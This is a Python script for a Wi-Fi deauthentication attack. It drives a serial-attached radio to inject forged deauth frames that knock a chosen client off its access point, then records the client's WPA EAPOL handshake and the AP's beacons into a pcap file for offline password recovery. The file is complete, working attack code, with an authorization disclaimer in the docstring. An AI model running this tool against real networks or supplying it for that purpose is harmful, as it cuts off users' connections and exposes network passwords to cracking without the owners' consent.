#!/usr/bin/env python3
"""Deauthorize one client of an authorized AP, then capture its reconnect.

The radio is muted (SET_CHANNEL 0) while TX_FRAME injects deauth frames, so
the serial link is not flooded during injection.  After the burst the radio
returns to the target channel and captures only:
  * EAPOL frames (to eapol.jsonl and handshake.pcap)
  * up to 6 beacons from the target AP (to handshake.pcap, so tools such as
    hcxpcapngtool can recover the SSID)

Capture stops early once M1 and M2 were seen and EAPOL has been quiet for
1.5 s, or after --listen seconds.  Reconnect timing is hardware dependent;
not every client reassociates within the listen window.

Use this only on networks and clients you own or have explicit permission
to test.  See the README for details.
"""
from __future__ import annotations

import argparse
import collections
import json
import signal
import struct
import sys
import time
from pathlib import Path

import att1_protocol as proto

EAPOL_LLC = b"\xaa\xaa\x03\x00\x00\x00\x88\x8e"


def deauth_frame(ap: bytes, sta: bytes, from_ap: bool, seq: int, reason: int) -> bytes:
    """Build a 26-byte deauth frame (no FCS) for the given direction."""
    frame = bytearray(26)
    frame[0] = 0xC0  # management / deauth, protocol version 0
    if from_ap:
        frame[4:10], frame[16:22] = sta, ap          # addr1=STA, addr2=AP
        frame[10:16] = ap
    else:
        frame[4:10] = ap
        frame[10:16] = sta                           # addr2=STA, addr3=AP
        frame[16:22] = ap
    frame[22:24] = struct.pack("<H", (seq & 0xFFF) << 4)
    frame[24:26] = struct.pack("<H", reason & 0xFFFF)
    return bytes(frame)


def radiotap_header(rate: int, channel: int, rssi: int | None) -> bytes:
    """Radiotap header: flags, rate, 2.4 GHz channel, signal, noise."""
    rt = struct.pack("<BBHI", 0, 0, 16, 0x6E)
    rt += bytes([0x00, rate & 0xFF])
    rt += struct.pack("<HH", proto.channel_to_frequency(channel), 0x00A0)
    rt += struct.pack("<bB", int(rssi) if rssi is not None else -40, 0)
    return rt


class PcapWriter:
    """Minimal radiotap pcap writer (link type 127, microsecond stamps)."""

    def __init__(self, path: Path):
        self.f = open(path, "wb")
        self.f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 127))

    def write(self, ts_ns: int, frame: bytes, channel: int, rate=0,
              rssi=None) -> None:
        pkt = radiotap_header(rate or 0, channel, rssi) + frame
        sec, nsec = divmod(ts_ns, 1_000_000_000)
        self.f.write(struct.pack("<IIII", sec, nsec // 1000, len(pkt), len(pkt)))
        self.f.write(pkt)

    def close(self) -> None:
        self.f.close()


def beacon_ssid(frame: bytes):
    """Return the SSID element bytes of a beacon, or None if absent."""
    if len(frame) < 36:
        return None
    pos = 36
    while pos + 2 <= len(frame):
        tag, ln = frame[pos], frame[pos + 1]
        if pos + 2 + ln > len(frame):
            return None
        if tag == 0:
            return bytes(frame[pos + 2:pos + 2 + ln])
        pos += 2 + ln
    return None


def main() -> int:
    ap = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--port", required=True,
                    help="serial device, e.g. /dev/ttyUSB0 or COM5")
    ap.add_argument("--channel", type=int, required=True, help="2.4 GHz channel (1..14)")
    ap.add_argument("--ap", required=True, help="target AP BSSID")
    ap.add_argument("--client", required=True, help="authorized client MAC")
    ap.add_argument("--ssid", default="",
                    help="target SSID (beacons must match it; recommend setting)")
    ap.add_argument("--duration", type=float, default=3.0, help="deauth burst seconds")
    ap.add_argument("--rate", type=float, default=20.0,
                    help="deauth frames/s (20 is reliable; high rates can NACK 0x03)")
    ap.add_argument("--listen", type=float, default=20.0, help="post-burst RX seconds")
    ap.add_argument("--reason", type=int, default=7, help="deauth reason code")
    ap.add_argument("--outdir", default=None,
                    help="output directory (default: captures/deauth-<timestamp>)")
    args = ap.parse_args()

    if not 1 <= args.channel <= 14:
        ap.error("--channel must be 1..14")
    if args.duration <= 0 or args.listen <= 0 or args.rate <= 0:
        ap.error("--duration, --listen and --rate must be positive")
    if not 0 <= args.reason <= 0xFFFF:
        ap.error("--reason must be a uint16")
    try:
        apb = proto.parse_mac(args.ap)
        stab = proto.parse_mac(args.client)
    except ValueError as exc:
        ap.error(str(exc))
    if apb == stab:
        ap.error("--ap and --client must be different MAC addresses")
    ssid_bytes = args.ssid.encode("utf-8")

    outdir = Path(args.outdir) if args.outdir else proto.timestamped_dir("captures", "deauth")
    outdir.mkdir(parents=True, exist_ok=True)
    logf = open(outdir / "run.log", "w", encoding="utf-8")
    eapf = open(outdir / "eapol.jsonl", "w", encoding="utf-8")
    pcap = PcapWriter(outdir / "handshake.pcap")

    def log(msg: str) -> None:
        line = f"{time.strftime('%H:%M:%S')} {msg}"
        print(line, flush=True)
        logf.write(line + "\n")
        logf.flush()

    tx = collections.Counter()
    nack_reasons = collections.Counter()
    listen = collections.Counter()
    target_mgmt = collections.Counter()
    eapol_msgs = set()
    eapol_events = []
    stop = {"flag": False, "sig": None}

    def on_signal(signum, _frame):
        stop["flag"] = True
        stop["sig"] = signum

    signal.signal(signal.SIGINT, on_signal)
    signal.signal(signal.SIGTERM, on_signal)

    def handle_rx(m):
        """Process one RX message; return True if it was an EAPOL frame."""
        eapol_before = listen["eapol"]
        if m["type"] != "RX_SHORT":
            return False
        f = m["frame"]
        if len(f) < 24:
            return False
        listen["rx_short"] += 1
        fc = f[0] | (f[1] << 8)
        ft = (fc >> 2) & 3
        sub = (fc >> 4) & 0xF
        a1, a2, a3 = f[4:10], f[10:16], f[16:22]
        ts = time.time_ns()
        ch = m.get("ch") or args.channel

        if stab in (a1, a2, a3):
            target_mgmt[(ft, sub)] += 1
            listen["target_frames"] += 1
            if ft == 2:
                listen["target_data"] += 1

        if (ft == 0 and sub == 8 and a2 == apb and listen["beacons"] < 6
                and (not ssid_bytes or beacon_ssid(f) == ssid_bytes)):
            pcap.write(ts, f, ch, m.get("rate"), m.get("rssi"))
            listen["beacons"] += 1

        if ft == 2 and not (fc & 0x4000) and EAPOL_LLC in f:
            ep = proto.parse_eapol(f)
            if ep:
                listen["eapol"] += 1
                if ep.get("msg"):
                    eapol_msgs.add(ep["msg"])
                ev = {
                    "ts_ns": ts,
                    "ts_wall": time.strftime("%H:%M:%S", time.localtime(ts / 1e9)),
                    "rssi": m.get("rssi"), "rate": m.get("rate"), "len": len(f),
                    "frame_hex": f.hex(), "eapol": ep,
                }
                eapol_events.append(ev)
                eapf.write(json.dumps(ev) + "\n")
                eapf.flush()
                pcap.write(ts, f, ch, m.get("rate"), m.get("rssi"))
                log(f"EAPOL msg={ep.get('msg')} replay={str(ep.get('replay'))[:16]} "
                    f"mic={str(ep.get('mic'))[:8]} nonce={str(ep.get('nonce'))[:8]} "
                    f"a1={ep.get('addr1')} a2={ep.get('addr2')} len={len(f)}")
        return listen["eapol"] != eapol_before

    ser = None
    reader = None
    stats = None
    stop_reason = "error"
    rx_elapsed = 0.0
    try:
        ser = proto.open_serial(args.port)
        reader = proto.MessageReader(ser)

        rsp = proto.set_max_length(ser, reader, 1500)
        log(f"SET_MAX_LENGTH -> {rsp}")
        rsp = proto.set_channel(ser, reader, args.channel)
        log(f"SET_CHANNEL({args.channel}) -> {rsp}")
        if rsp is not None and rsp.get("ch") != args.channel:
            raise RuntimeError(f"radio refused channel {args.channel}: {rsp}")

        # ---- TX phase: RX off, inject deauth frames -------------------------
        rsp = proto.set_channel(ser, reader, 0)
        log(f"RX off -> {rsp}; deauth {args.client} via {args.ap} "
            f"{args.duration}s @ {args.rate}/s")
        if rsp is None or rsp.get("ch") != 0:
            raise RuntimeError(f"could not disable RX for TX phase: {rsp}")
        proto.drain_pending(reader, 0.2)

        period = 1.0 / args.rate
        start = time.monotonic()
        next_t = start
        end_t = start + args.duration
        fnum = 1
        last_log = start
        while not stop["flag"] and time.monotonic() < end_t:
            from_ap = (fnum % 2 == 1)
            frm = deauth_frame(apb, stab, from_ap, fnum, args.reason)
            ser.write(proto.cmd_tx_frame(fnum, frm))
            ser.flush()
            tx["sent"] += 1
            got = None
            resp_end = time.monotonic() + 0.08
            while time.monotonic() < resp_end:
                m = reader.read_message(
                    timeout=max(0.0, min(0.005, resp_end - time.monotonic())))
                if (m and m["type"] in ("TX_FRAME_RSP", "TX_FRAME_NACK")
                        and m.get("num") == (fnum & 0xFFFFFFFF)):
                    got = m
                    break
            if got is None:
                tx["timeout"] += 1
            elif got["type"] == "TX_FRAME_RSP":
                tx["rsp"] += 1
            else:
                tx["nack"] += 1
                nack_reasons[proto.NACK_REASONS.get(got.get("reason"),
                                                    f"0x{got.get('reason', 0):02x}")] += 1
            fnum = (fnum + 1) & 0xFFFFFFFF
            now = time.monotonic()
            if now - last_log >= 1.0:
                last_log = now
                log(f"TX t={now - start:4.1f}s sent={tx['sent']} rsp={tx['rsp']} "
                    f"nack={tx['nack']} timeout={tx['timeout']} resyncs={reader.resyncs}")
            next_t += period
            sleep_for = next_t - time.monotonic()
            if sleep_for > 0:
                time.sleep(sleep_for)
            else:
                next_t = time.monotonic()
        log(f"TX done sent={tx['sent']} rsp={tx['rsp']} nack={tx['nack']} "
            f"timeout={tx['timeout']} reasons={dict(nack_reasons)}")

        # ---- RX phase: listen for reconnect management frames and EAPOL ----
        stop_reason = "signal" if stop["flag"] else "listen-timeout"
        if not stop["flag"]:
            ser.write(proto.cmd_set_channel(args.channel))
            ser.flush()
            t_rx0 = time.monotonic()
            rx_started = False
            t_last_eapol = None
            last_log = t_rx0
            log(f"RX on ch{args.channel}; listening {args.listen}s for {args.client}")
            while not stop["flag"]:
                mono = time.monotonic()
                elapsed = mono - t_rx0
                if elapsed >= args.listen:
                    break
                m = reader.read_message(timeout=max(0.0, min(0.02, args.listen - elapsed)))
                if m is not None:
                    if not rx_started:
                        if m["type"] == "SET_CHANNEL_RSP":
                            rx_started = True
                            if m.get("ch") != args.channel:
                                log(f"SET_CHANNEL({args.channel}) failed: {m}")
                                stop_reason = "channel-error"
                                break
                            log(f"RX on ch{args.channel} at t={elapsed:.2f}s")
                        elif m["type"] == "RX_SHORT":
                            handle_rx(m)
                    elif m["type"] == "RX_SHORT":
                        if handle_rx(m):
                            t_last_eapol = mono
                if rx_started and elapsed >= 2.0:
                    enough = ("M1" in eapol_msgs and "M2" in eapol_msgs)
                    idle = (t_last_eapol is not None
                            and mono - t_last_eapol >= 1.5 and mono - t_rx0 >= 2.5)
                    if enough and idle:
                        log(f"Early stop: handshake captured, idle {mono - t_last_eapol:.2f}s")
                        stop_reason = "eapol-quiet"
                        break
                if mono - last_log >= 1.0:
                    last_log = mono
                    log(f"LISTEN t={elapsed:4.1f}s rx={listen['rx_short']} "
                        f"target={listen['target_frames']} target_data={listen['target_data']} "
                        f"eapol={listen['eapol']} msgs={sorted(eapol_msgs)} "
                        f"beacons={listen['beacons']} resyncs={reader.resyncs}")
            rx_elapsed = time.monotonic() - t_rx0
            log(f"LISTEN done t={rx_elapsed:.1f}s rx_short={listen['rx_short']} "
                f"target_frames={listen['target_frames']} target_data={listen['target_data']} "
                f"eapol={listen['eapol']} msgs={sorted(eapol_msgs)} "
                f"beacons={listen['beacons']} resyncs={reader.resyncs}")
    finally:
        if ser is not None:
            try:
                rsp = proto.set_channel(ser, reader, 0, timeout=1.0)
                log(f"SET_CHANNEL(0) -> {rsp}")
            except Exception as exc:
                log(f"SET_CHANNEL(0) error: {exc}")
            try:
                stats = proto.get_stats(ser, reader, timeout=1.5)
            except Exception as exc:
                stats = {"error": str(exc)}
            summary = {
                "args": vars(args),
                "stop_reason": stop_reason,
                "rx_seconds": rx_elapsed,
                "tx": {**{k: tx[k] for k in ("sent", "rsp", "nack", "timeout")},
                       "nack_reasons": dict(nack_reasons)},
                "listen": dict(listen),
                "target_mgmt": {f"type{ft}/sub{sub}": n for (ft, sub), n in target_mgmt.items()},
                "eapol_msgs": sorted(eapol_msgs),
                "eapol_count": len(eapol_events),
                "eapol_events": eapol_events,
                "resyncs": reader.resyncs if reader else 0,
                "stats": stats,
            }
            (outdir / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
            log(f"SUMMARY stop={stop_reason} tx={dict(tx)} listen={dict(listen)} "
                f"eapol={len(eapol_events)} msgs={sorted(eapol_msgs)}")
            try:
                ser.close()
            except Exception:
                pass
        pcap.close()
        eapf.close()
        logf.close()

    return 0 if stop_reason != "error" else 1


if __name__ == "__main__":
    sys.exit(main())
